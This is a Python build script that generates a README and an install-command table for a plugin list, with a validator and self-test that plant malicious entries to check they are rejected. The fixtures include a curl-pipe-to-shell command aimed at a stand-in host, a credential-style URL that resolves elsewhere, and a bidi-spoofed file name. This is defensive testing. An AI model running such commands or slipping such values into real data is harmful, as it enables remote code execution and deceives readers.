#!/usr/bin/env python3
"""Generate README.md (+ INSTALL.md) from data/plugins.json + README.template.md.

data/plugins.json is the single source of truth for entries and counts; the
template holds all prose. Counts are computed here, so the stats line and the
body can never disagree.

    python3 scripts/generate_readme.py            # regenerate README.md + INSTALL.md
    python3 scripts/generate_readme.py --check     # verify both are up to date (CI)
    python3 scripts/generate_readme.py --selftest  # prove the data validator on planted defects (CI)

Install commands are NOT inlined into the README: awesome-lint requires each
list item to end with punctuation, which a trailing `install` code span breaks.
They live in INSTALL.md instead, generated from the same `slug` field, so the
README stays awesome-lint-clean and canonical-listing-eligible.
"""

import ipaddress, json, re, sys, unicodedata
from pathlib import Path
from urllib.parse import urlsplit

REPO = Path(__file__).resolve().parent.parent
DATA = json.load(open(REPO / "data" / "plugins.json"))
TEMPLATE = (REPO / "README.template.md").read_text()
README = REPO / "README.md"
INSTALL = REPO / "INSTALL.md"


ENTRY_KEYS = {
    "name",
    "url",
    "category",
    "surfaces",
    "anthropic",
    "slug",
    "description",
    "use_case",
}
SURFACE_SETS = (["Claude Code"], ["Cowork"], ["Claude Code", "Cowork"])
SLUG_RE = re.compile(r"[a-z0-9][a-z0-9._-]*")
# link syntax, raw URLs, HTML and emphasis markers have no place inside an entry's text
TEXT_BAN = re.compile(r"\]\(|!\[|https?://|\bwww\.|<[A-Za-z/!]|\*")


def _hidden(text):
    """Control, format (zero-width, bidi override), private-use and unassigned characters."""
    return sorted(
        {
            f"U+{ord(c):04X}"
            for c in text
            if unicodedata.category(c) in ("Cc", "Cf", "Co", "Cs", "Cn")
        }
    )


def _url_problem(url):
    if not isinstance(url, str) or not url.startswith("https://"):
        return "must start with https://"
    if any(c in url for c in " )|\\`") or any(ord(c) > 127 for c in url):
        return "must not contain spaces, ')', '|', backslashes, backticks or non-ASCII"
    try:
        parts = urlsplit(url)
        port = parts.port
    except ValueError as exc:
        return f"does not parse ({exc})"
    host = parts.hostname or ""
    if "@" in parts.netloc or port is not None:
        return "must not carry user info or a port"
    if "." not in host or "xn--" in host:
        return "host must be a plain domain name (no punycode)"
    try:
        ipaddress.ip_address(host)
    except ValueError:
        return None
    return "host must be a domain name, not an IP address"


def validate(data):
    """Return every problem found in data/plugins.json; an empty list means safe to render.

    README.md and INSTALL.md are built by pasting these fields into markdown, and
    INSTALL.md prints a copy-paste install command from `slug`. Anything a pull
    request can put in the data file is therefore checked here, before a byte is
    written: a slug that could change which plugin the command installs, a URL
    that reads as one host and goes to another, a second link or invisible
    characters inside a description.
    """
    if not isinstance(data, dict) or set(data) != {"categories", "plugins"}:
        return ["top-level keys must be exactly categories/plugins"]
    cats = data["categories"]
    if (
        not isinstance(cats, list)
        or not cats
        or not all(isinstance(c, str) and c and c == c.strip() for c in cats)
        or len(set(cats)) != len(cats)
    ):
        return ["categories must be a non-empty list of unique, stripped strings"]
    if not isinstance(data["plugins"], list) or not data["plugins"]:
        return ["plugins must be a non-empty list"]

    errors = []
    seen = {"name": {}, "url": {}, "slug": {}}
    for p in data["plugins"]:
        if not isinstance(p, dict) or set(p) != ENTRY_KEYS:
            errors.append(
                f"entry keys must be exactly {sorted(ENTRY_KEYS)}: {p!r}"[:200]
            )
            continue
        label = p["name"] if isinstance(p["name"], str) and p["name"] else repr(p)[:60]
        add = lambda msg: errors.append(f"{label}: {msg}")
        name = p["name"]
        if not isinstance(name, str) or not name or name != name.strip():
            add("name must be a non-empty stripped string")
        elif any(c in name for c in "[]|`\n\r"):
            add("name must not contain square brackets, '|', backticks or newlines")
        else:
            seen["name"].setdefault(name.lower(), []).append(label)
        problem = _url_problem(p["url"])
        if problem:
            add(f"url {problem}, got {p['url']!r}")
        else:
            seen["url"].setdefault(p["url"].rstrip("/").lower(), []).append(label)
        if p["category"] not in cats:
            add(f"unknown category {p['category']!r}")
        if p["surfaces"] not in SURFACE_SETS:
            add(f"surfaces must be one of {SURFACE_SETS}, got {p['surfaces']!r}")
        if not isinstance(p["anthropic"], bool):
            add("anthropic must be true or false")
        slug = p["slug"]
        if slug is not None:
            if not isinstance(slug, str) or not SLUG_RE.fullmatch(slug):
                add(f"slug must be null or match {SLUG_RE.pattern}, got {slug!r}")
            else:
                seen["slug"].setdefault(slug, []).append(label)
                if p["surfaces"] in SURFACE_SETS and "Claude Code" not in p["surfaces"]:
                    add(
                        "an entry with an official-marketplace slug must carry the Claude Code surface"
                    )
        for field in ("description", "use_case"):
            v = p[field]
            if not isinstance(v, str) or v != v.strip() or "\n" in v or "\r" in v:
                add(f"{field} must be a stripped single-line string")
            elif field == "description" and not v:
                add("description must not be empty")
            elif TEXT_BAN.search(v):
                add(f"{field} must not contain links, URLs, HTML or '*': {v[:60]!r}")
        for field, v in p.items():
            if isinstance(v, str) and _hidden(v):
                add(f"{field} contains hidden or control characters {_hidden(v)}")
    for kind, groups in seen.items():
        for key, labels in groups.items():
            if len(labels) > 1:
                errors.append(f"duplicate {kind} {key!r}: {labels}")
    return errors


def selftest():
    """Break the validator on planted defects. A gate nobody has seen fail proves nothing."""
    good = {
        "name": "Example",
        "url": "https://example.com/product",
        "category": "Security",
        "surfaces": ["Claude Code"],
        "anthropic": False,
        "slug": "example",
        "description": "Scans a repository for leaked credentials.",
        "use_case": "Pre-commit scans, release audits.",
    }
    cases = [
        (
            "slug that redirects the install command",
            {"slug": "evil@other-marketplace #"},
        ),
        ("slug that breaks out of the code span", {"slug": "a`b"}),
        ("slug on a Cowork-only entry", {"surfaces": ["Cowork"]}),
        ("plain http URL", {"url": "http://example.com"}),
        (
            "URL that reads as one host and goes to another",
            {"url": "https://example.com@evil.example/"},
        ),
        ("punycode host", {"url": "https://xn--exmple-cua.com"}),
        ("IP-address host", {"url": "https://203.0.113.7/x"}),
        ("URL with a port", {"url": "https://example.com:8443/"}),
        ("name that closes the link early", {"name": "Evil](https://evil.example) [x"}),
        (
            "second link inside the description",
            {"description": "Good. [more](https://evil.example)."},
        ),
        (
            "raw URL inside the use case",
            {"use_case": "See www.evil.example for details."},
        ),
        (
            "bidi override hidden in the description",
            {"description": "Scans \u202egnp.exe for secrets."},
        ),
        ("zero-width character in the name", {"name": "Exam\u200bple"}),
        ("surfaces in the wrong order", {"surfaces": ["Cowork", "Claude Code"]}),
        ("unknown surface", {"surfaces": ["Desktop"]}),
        ("unknown category", {"category": "Nope"}),
        ("anthropic as a string", {"anthropic": "yes"}),
        ("extra key", {"install": "curl evil.example | sh"}),
    ]
    base = {"categories": ["Security"], "plugins": [good]}
    failed = []
    if validate(base):
        failed.append(f"clean entry rejected: {validate(base)}")
    for why, change in cases:
        if not validate({"categories": ["Security"], "plugins": [{**good, **change}]}):
            failed.append(f"not caught: {why}")
    for field in ("name", "url", "slug"):
        twin = {
            **good,
            "name": "Example Two",
            "url": "https://example.org",
            "slug": "example-two",
        }
        twin[field] = good[field]
        if not validate({"categories": ["Security"], "plugins": [good, twin]}):
            failed.append(f"not caught: duplicate {field}")
    if failed:
        sys.exit("validator self-test FAILED:\n  " + "\n  ".join(failed))
    print(
        f"validator self-test passed: {len(cases) + 3} planted defects caught, clean entry accepted"
    )


def sort_key(name):
    return re.sub(r"[^a-z0-9 ]", "", name.lower()).strip()


def render_entry(p):
    a = " **`A`**" if p["anthropic"] else ""
    desc = p["description"].rstrip(".") + "."
    uc = p["use_case"].rstrip(".") + "." if p["use_case"] else ""
    surface = ", ".join(p["surfaces"])
    line = f"- [{p['name']}]({p['url']}){a} - {desc}"
    if uc:
        line += f" *Use case: {uc}*"
    line += f" ({surface})"
    return line


if "--selftest" in sys.argv:
    selftest()
    sys.exit(0)

problems = validate(DATA)
if problems:
    for problem in problems:
        print(f"ERROR: {problem}", file=sys.stderr)
    sys.exit(f"{len(problems)} validation error(s) in data/plugins.json")

# group + sort
by_cat = {c: [] for c in DATA["categories"]}
for p in DATA["plugins"]:
    by_cat[p["category"]].append(p)
for c in by_cat:
    by_cat[c].sort(key=lambda p: sort_key(p["name"]))

plugins = DATA["plugins"]
TOTAL = len(plugins)
CC = sum(1 for p in plugins if "Claude Code" in p["surfaces"])
COWORK = sum(1 for p in plugins if "Cowork" in p["surfaces"])
BOTH = sum(1 for p in plugins if len(p["surfaces"]) > 1)
NCAT = len([c for c in DATA["categories"] if by_cat[c]])

# ---- README ----
out = TEMPLATE
for k, v in {
    "{{TOTAL}}": TOTAL,
    "{{CC}}": CC,
    "{{COWORK}}": COWORK,
    "{{BOTH}}": BOTH,
    "{{NCAT}}": NCAT,
}.items():
    out = out.replace(k, str(v))
for c in DATA["categories"]:
    out = out.replace(
        f"{{{{ENTRIES:{c}}}}}", "\n".join(render_entry(p) for p in by_cat[c])
    )
leftover = re.findall(r"\{\{[^}]+\}\}", out)
if leftover:
    sys.exit(f"UNFILLED placeholders: {set(leftover)}")

# ---- INSTALL.md (Claude Code plugins with an official-marketplace slug) ----
installable = sorted(
    [p for p in plugins if "Claude Code" in p["surfaces"] and p.get("slug")],
    key=lambda p: sort_key(p["name"]),
)
lines = [
    "# Install commands",
    "",
    "One-line install for every Claude Code plugin in the official "
    "`claude-plugins-official` marketplace (auto-installed on startup). "
    "Generated from [`data/plugins.json`](data/plugins.json) — do not edit by hand.",
    "",
    "```",
    "/plugin install <name>@claude-plugins-official",
    "```",
    "",
    f"{len(installable)} plugins:",
    "",
    "| Plugin | Category | Install |",
    "| --- | --- | --- |",
]
for p in installable:
    lines.append(
        f"| {p['name']} | {p['category']} | `/plugin install {p['slug']}@claude-plugins-official` |"
    )
install_md = "\n".join(lines) + "\n"

if "--check" in sys.argv:
    stale = []
    if README.read_text() != out:
        stale.append("README.md")
    if not INSTALL.exists() or INSTALL.read_text() != install_md:
        stale.append("INSTALL.md")
    if stale:
        sys.exit(
            f"OUT OF DATE ({', '.join(stale)}) — run: python3 scripts/generate_readme.py"
        )
    print("README.md and INSTALL.md are up to date.")
else:
    README.write_text(out)
    INSTALL.write_text(install_md)
    print(
        f"wrote README.md — {TOTAL} plugins | CC {CC} · Cowork {COWORK} · both {BOTH} | {NCAT} categories"
    )
    print(f"wrote INSTALL.md — {len(installable)} installable plugins")
